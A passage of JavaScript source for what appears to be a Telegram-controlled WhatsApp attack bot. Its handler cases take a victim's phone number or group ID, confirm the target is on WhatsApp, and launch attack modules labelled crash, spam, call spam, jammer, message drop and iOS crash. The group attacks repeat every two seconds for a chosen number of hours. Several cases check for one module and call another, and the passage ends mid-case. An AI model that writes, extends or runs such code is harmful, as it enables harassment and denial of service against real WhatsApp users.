                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 كراش`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_crashspam_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Crash Spam on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (UitoyaLogic && UitoyaLogic.Uitoya) {
                            await UitoyaLogic.Uitoya(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Crash Spam`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 كراش سبام`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_brutality_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Brutality on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (foxOutBrutalLogic && foxOutBrutalLogic.foxOutBrutal) {
                            await ZenoDelayNewBetaLogic.ZenoDelayNewBeta(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Brutality`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 برتاليتي`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_jammer_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Jammer on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (foxDelay1Logic && foxDelay1Logic.foxDelay1) {
                            await foxDelay1Logic.foxDelay1(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Jammer`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 جامبر`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_foxdelay_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Fox Delay on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (crashinvisibleLogic && crashinvisibleLogic.crashinvisible) {
                            await crashinvisibleLogic.crashinvisible(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Fox Delay`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 ديلاي فوكس`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_invisible_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Invisible on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (BetaDelayLogic && BetaDelayLogic.BetaDelay) {
                            await BetaDelayLogic.BetaDelay(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Invisible`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 مخفي`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_msgdro_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Message Drop on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (jondelaytestLogic && jondelaytestLogic.jondelaytest) {
                            await jondelaytestLogic.jondelaytest(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Message Drop`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 إسقاط رسائل`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_callspam_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Call Spam on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        if (sendOfferCallLogic && sendOfferCallLogic.sendOfferCall) {
                            await sendOfferCallLogic.sendOfferCall(client, targetJid);
                        } else {
                            await ctx.reply(lang === 'en' ? '❌ Module not loaded yet' : '❌ الملف غير موجود بعد');
                            return;
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Targeted</b> ${targetNum}\n📱 Call Spam`
                            : `✅ <b>تم استهداف</b> ${targetNum}\n📱 سبام مكالمات`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_groupmix_target': {
                    const targetJid = ctx.message.text;
                    if (!waSessions[chatId] || waSessions[chatId].length === 0) {
                        clearState(userId);
                        await ctx.reply(lang === 'en' ? '❌ You must pair your personal number first.' : '❌ لازم تربط رقمك الشخصي الأول.');
                        return;
                    }
                    if (!targetJid || !targetJid.endsWith('@g.us')) {
                        await ctx.reply(lang === 'en' ? '❌ Invalid JID. Example: 120363xxx@g.us' : '❌ JID غير صحيح. مثال: 120363xxx@g.us');
                        return;
                    }
                    state.data.target = targetJid;
                    state.action = 'enter_groupmix_target_duration';
                    const kb = createCancelKeyboard(lang);
                    const msg = lang === 'en'
                        ? `<blockquote>${CE.people} Target: <code>${targetJid}</code>\n\nSend duration in hours.\nExample: <code>1</code></blockquote>`
                        : `<blockquote>${CE.people} الهدف: <code>${targetJid}</code>\n\nأرسل المدة بالساعات.\nمثال: <code>1</code></blockquote>`;
                    await ctx.reply(msg, { reply_markup: kb, parse_mode: 'HTML' });
                    break;
                }
                case 'enter_groupmix_target_duration': {
                    const duration = ctx.message.text;
                    const targetJid = state.data.target;
                    clearState(userId);
                    if (!waSessions[chatId] || waSessions[chatId].length === 0) {
                        await ctx.reply(lang === 'en' ? '❌ You must pair your personal number first.' : '❌ لازم تربط رقمك الشخصي الأول.');
                        return;
                    }
                    const session = waSessions[chatId][Math.floor(Math.random() * waSessions[chatId].length)];
                    const client = session.sock;
                    try {
                        log('command', ctx.from.first_name, `Group Mix on ${targetJid}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetJid, lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        const hours = parseInt(duration) || 1;
                        const endTime = Date.now() + hours * 60 * 60 * 1000;
                        const delayMs = 2000;
                        while (Date.now() < endTime) {
                            if (chatFrezz0eLogic && chatFrezz0eLogic.chatFrezz0e) {
                                await crashmsgLogic.crashmsg(client, targetJid);
                            }
                            await new Promise(res => setTimeout(res, delayMs));
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Finished group targeting</b> ${targetJid}\n⏱️ ${hours} hour(s)`
                            : `✅ <b>تم استهداف الجروب</b> ${targetJid}\n⏱️ ${hours} ساعة`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_betagc_target': {
                    const targetJid = ctx.message.text;
                    if (!waSessions[chatId] || waSessions[chatId].length === 0) {
                        clearState(userId);
                        await ctx.reply(lang === 'en' ? '❌ You must pair your personal number first.' : '❌ لازم تربط رقمك الشخصي الأول.');
                        return;
                    }
                    if (!targetJid || !targetJid.endsWith('@g.us')) {
                        await ctx.reply(lang === 'en' ? '❌ Invalid JID. Example: 120363xxx@g.us' : '❌ JID غير صحيح. مثال: 120363xxx@g.us');
                        return;
                    }
                    state.data.target = targetJid;
                    state.action = 'enter_betagc_target_duration';
                    const kb = createCancelKeyboard(lang);
                    const msg = lang === 'en'
                        ? `<blockquote>${CE.people} Target: <code>${targetJid}</code>\n\nSend duration in hours.\nExample: <code>1</code></blockquote>`
                        : `<blockquote>${CE.people} الهدف: <code>${targetJid}</code>\n\nأرسل المدة بالساعات.\nمثال: <code>1</code></blockquote>`;
                    await ctx.reply(msg, { reply_markup: kb, parse_mode: 'HTML' });
                    break;
                }
                case 'enter_betagc_target_duration': {
                    const duration = ctx.message.text;
                    const targetJid = state.data.target;
                    clearState(userId);
                    if (!waSessions[chatId] || waSessions[chatId].length === 0) {
                        await ctx.reply(lang === 'en' ? '❌ You must pair your personal number first.' : '❌ لازم تربط رقمك الشخصي الأول.');
                        return;
                    }
                    const session = waSessions[chatId][Math.floor(Math.random() * waSessions[chatId].length)];
                    const client = session.sock;
                    try {
                        log('command', ctx.from.first_name, `Beta Group on ${targetJid}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetJid, lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        const hours = parseInt(duration) || 1;
                        const endTime = Date.now() + hours * 60 * 60 * 1000;
                        const delayMs = 2000;
                        while (Date.now() < endTime) {
                            if (chatFrezz0eLogic && chatFrezz0eLogic.chatFrezz0e) {
                                await foxdelaybetabbLogic.foxdelaybetabb(client, targetJid);
                            }
                            await new Promise(res => setTimeout(res, delayMs));
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Finished group targeting</b> ${targetJid}\n⏱️ ${hours} hour(s)`
                            : `✅ <b>تم استهداف الجروب</b> ${targetJid}\n⏱️ ${hours} ساعة`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_killgroup_target': {
                    const targetJid = ctx.message.text;
                    if (!waSessions[chatId] || waSessions[chatId].length === 0) {
                        clearState(userId);
                        await ctx.reply(lang === 'en' ? '❌ You must pair your personal number first.' : '❌ لازم تربط رقمك الشخصي الأول.');
                        return;
                    }
                    if (!targetJid || !targetJid.endsWith('@g.us')) {
                        await ctx.reply(lang === 'en' ? '❌ Invalid JID. Example: 120363xxx@g.us' : '❌ JID غير صحيح. مثال: 120363xxx@g.us');
                        return;
                    }
                    state.data.target = targetJid;
                    state.action = 'enter_killgroup_target_duration';
                    const kb = createCancelKeyboard(lang);
                    const msg = lang === 'en'
                        ? `<blockquote>${CE.people} Target: <code>${targetJid}</code>\n\nSend duration in hours.\nExample: <code>1</code></blockquote>`
                        : `<blockquote>${CE.people} الهدف: <code>${targetJid}</code>\n\nأرسل المدة بالساعات.\nمثال: <code>1</code></blockquote>`;
                    await ctx.reply(msg, { reply_markup: kb, parse_mode: 'HTML' });
                    break;
                }
                case 'enter_killgroup_target_duration': {
                    const duration = ctx.message.text;
                    const targetJid = state.data.target;
                    clearState(userId);
                    if (!waSessions[chatId] || waSessions[chatId].length === 0) {
                        await ctx.reply(lang === 'en' ? '❌ You must pair your personal number first.' : '❌ لازم تربط رقمك الشخصي الأول.');
                        return;
                    }
                    const session = waSessions[chatId][Math.floor(Math.random() * waSessions[chatId].length)];
                    const client = session.sock;
                    try {
                        log('command', ctx.from.first_name, `Kill Group on ${targetJid}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetJid, lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        const hours = parseInt(duration) || 1;
                        const endTime = Date.now() + hours * 60 * 60 * 1000;
                        const delayMs = 2000;
                        while (Date.now() < endTime) {
                            if (chatFrezz0eLogic && chatFrezz0eLogic.chatFrezz0e) {
                                await foxdelaybetapLogic.foxdelaybetap(client, targetJid);
                            }
                            await new Promise(res => setTimeout(res, delayMs));
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Finished group targeting</b> ${targetJid}\n⏱️ ${hours} hour(s)`
                            : `✅ <b>تم استهداف الجروب</b> ${targetJid}\n⏱️ ${hours} ساعة`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }
                case 'enter_xgroupxxx_target': {
                    const targetJid = ctx.message.text;
                    if (!waSessions[chatId] || waSessions[chatId].length === 0) {
                        clearState(userId);
                        await ctx.reply(lang === 'en' ? '❌ You must pair your personal number first.' : '❌ لازم تربط رقمك الشخصي الأول.');
                        return;
                    }
                    if (!targetJid || !targetJid.endsWith('@g.us')) {
                        await ctx.reply(lang === 'en' ? '❌ Invalid JID. Example: 120363xxx@g.us' : '❌ JID غير صحيح. مثال: 120363xxx@g.us');
                        return;
                    }
                    state.data.target = targetJid;
                    state.action = 'enter_xgroupxxx_target_duration';
                    const kb = createCancelKeyboard(lang);
                    const msg = lang === 'en'
                        ? `<blockquote>${CE.people} Target: <code>${targetJid}</code>\n\nSend duration in hours.\nExample: <code>1</code></blockquote>`
                        : `<blockquote>${CE.people} الهدف: <code>${targetJid}</code>\n\nأرسل المدة بالساعات.\nمثال: <code>1</code></blockquote>`;
                    await ctx.reply(msg, { reply_markup: kb, parse_mode: 'HTML' });
                    break;
                }
                case 'enter_xgroupxxx_target_duration': {
                    const duration = ctx.message.text;
                    const targetJid = state.data.target;
                    clearState(userId);
                    if (!waSessions[chatId] || waSessions[chatId].length === 0) {
                        await ctx.reply(lang === 'en' ? '❌ You must pair your personal number first.' : '❌ لازم تربط رقمك الشخصي الأول.');
                        return;
                    }
                    const session = waSessions[chatId][Math.floor(Math.random() * waSessions[chatId].length)];
                    const client = session.sock;
                    try {
                        log('command', ctx.from.first_name, `Group Crash on ${targetJid}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo,
                            { caption: BvgNORLove(targetJid, lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' }
                        );
                        const hours = parseInt(duration) || 1;
                        const endTime = Date.now() + hours * 60 * 60 * 1000;
                        const delayMs = 2000;
                        while (Date.now() < endTime) {
                            if (invigroupLogic && invigroupLogic.invigroup) {
                                await groupInInvisLogic.groupInInvis(client, targetJid);
                            }
                            await new Promise(res => setTimeout(res, delayMs));
                        }
                        const doneMsg = lang === 'en'
                            ? `✅ <b>Finished group targeting</b> ${targetJid}\n⏱️ ${hours} hour(s)`
                            : `✅ <b>تم استهداف الجروب</b> ${targetJid}\n⏱️ ${hours} ساعة`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }

                
                                case 'enter_scarspam_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Scar Spam on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo, { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' });
                        if (ScarDelayspamLogic && ScarDelayspamLogic.ScarDelayspam) { await ScarDelayspamLogic.ScarDelayspam(client, targetJid); }
                        const doneMsg = lang === 'en' ? `✅ <b>Targeted</b> ${targetNum}\n📱 Scar Spam` : `✅ <b>تم استهداف</b> ${targetNum}\n📱 سكار سبام`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }

                case 'enter_zanydelay_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Zany Delay on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo, { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' });
                        if (delayzanybytoyaLogic && delayzanybytoyaLogic.delayzanybytoya) { await delayzanybytoyaLogic.delayzanybytoya(client, targetJid, true); }
                        const doneMsg = lang === 'en' ? `✅ <b>Targeted</b> ${targetNum}\n📱 Zany Delay` : `✅ <b>تم استهداف</b> ${targetNum}\n📱 زاني ديلاي`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }

                case 'enter_visloc_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Vis Location on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo, { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' });
                        if (InVisDelayLocLogic && InVisDelayLocLogic.InVisDelayLoc) { await InVisDelayLocLogic.InVisDelayLoc(client, targetJid); }
                        const doneMsg = lang === 'en' ? `✅ <b>Targeted</b> ${targetNum}\n📱 Vis Location` : `✅ <b>تم استهداف</b> ${targetNum}\n📱 موقع خفي`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }

                case 'enter_iosctt_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `iOS Contact on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo, { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' });
                        if (iosCttLogic && iosCttLogic.iosCtt) { await iosCttLogic.iosCtt(client, targetJid); }
                        const doneMsg = lang === 'en' ? `✅ <b>Targeted</b> ${targetNum}\n📱 iOS Contact` : `✅ <b>تم استهداف</b> ${targetNum}\n📱 iOS جهة اتصال`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }

                case 'enter_xiosinv_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `iOS X-Invis on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo, { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' });
                        if (xiosinvLogic && xiosinvLogic.xiosinv) { await xiosinvLogic.xiosinv(client, targetJid); }
                        const doneMsg = lang === 'en' ? `✅ <b>Targeted</b> ${targetNum}\n📱 iOS X-Invis` : `✅ <b>تم استهداف</b> ${targetNum}\n📱 iOS مخفي-X`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }

                case 'enter_crashmsg_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
